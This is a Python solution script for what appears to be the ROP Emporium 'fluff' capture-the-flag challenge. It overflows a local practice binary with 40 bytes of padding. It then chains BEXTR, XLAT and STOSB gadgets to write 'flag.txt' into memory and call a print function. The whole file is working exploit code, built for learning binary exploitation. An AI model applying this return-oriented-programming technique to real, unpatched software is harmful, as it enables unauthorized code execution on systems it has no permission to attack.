import subprocess

#BEXTR     RBX,RCX,RDX -> stores value in AL
#stosb -> store the value of AL into [RDI]
#XLAT RBX -> this sets AL to [Rbx+Al]

proc = subprocess.Popen(['./fluff'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
print(proc.stdout.read1().decode())

print(f'sudo gdb ./split --ex \'attach {proc.pid}\' --ex \'b *0x40060b\'  --ex \'b *0x400638\' --ex \'layout asm\' --ex \'layout regs\' --ex \'b *0x400634\' --ex \'b *0x400628\' --ex \'handle SIGILL nostop print nopass\'')
input("t:")

def long(v):
    return v.to_bytes(length=8, byteorder='little')

def get_rbx(value):
    al_val_payload = b''

      # 0040062a 5a            POP       RDX
      # 0040062b 59            POP       RCX
      # 0040062c 48 81 c1      ADD       RCX,0x3ef2
      #         f2 3e 00 
      #         00
      # 00400633 c4 e2 e8      BEXTR     RBX,RCX,RDX
      #         f7 d9
      # 00400638 c3            RET

    al_val_payload += long(0x40062a)

    # extract 32 bits
    al_val_payload += long((32 << 8) | 0)

    # program adds 0x3ef2 to rcx, so we need to subtract 0x3ef2
    al_val_payload += long(value - 0x3ef2)
    return al_val_payload

def build_flag(init_value):
    payload = b''

    characters = {
            'f': 0x4006a6,
            'l': 0x4003c1,
            'a': 0x400418,
            'g': 0x4007a0,
            '.': 0x400553,
            't': 0x400419,
            'x': 0x400751,
            'T': 0x400419,
    }

    first = True
    last_char = ''
    i = 0
    for char, address, in characters.items():
        # address of character to write
        if first:
            payload += get_rbx(address-init_value)
            first = False
        else:
            payload += get_rbx(address-ord(last_char))

        # load character into rax
        payload += long(0x400628)

        # pop rdi, ret
        payload += long(0x4006a3)
        payload += long(0x601038 + i)

        # store AL into [RDI + 0x0]
        payload += long(0x400639)

        i += 1
        last_char = char.lower()

    return payload

payload = b'A' * 40
payload += build_flag(11) # starting value of rax

# pop rdi, ret
payload += long(0x4006a3)
payload += long(0x601038)

# print func
payload += long(0x400620)

print(payload)

proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

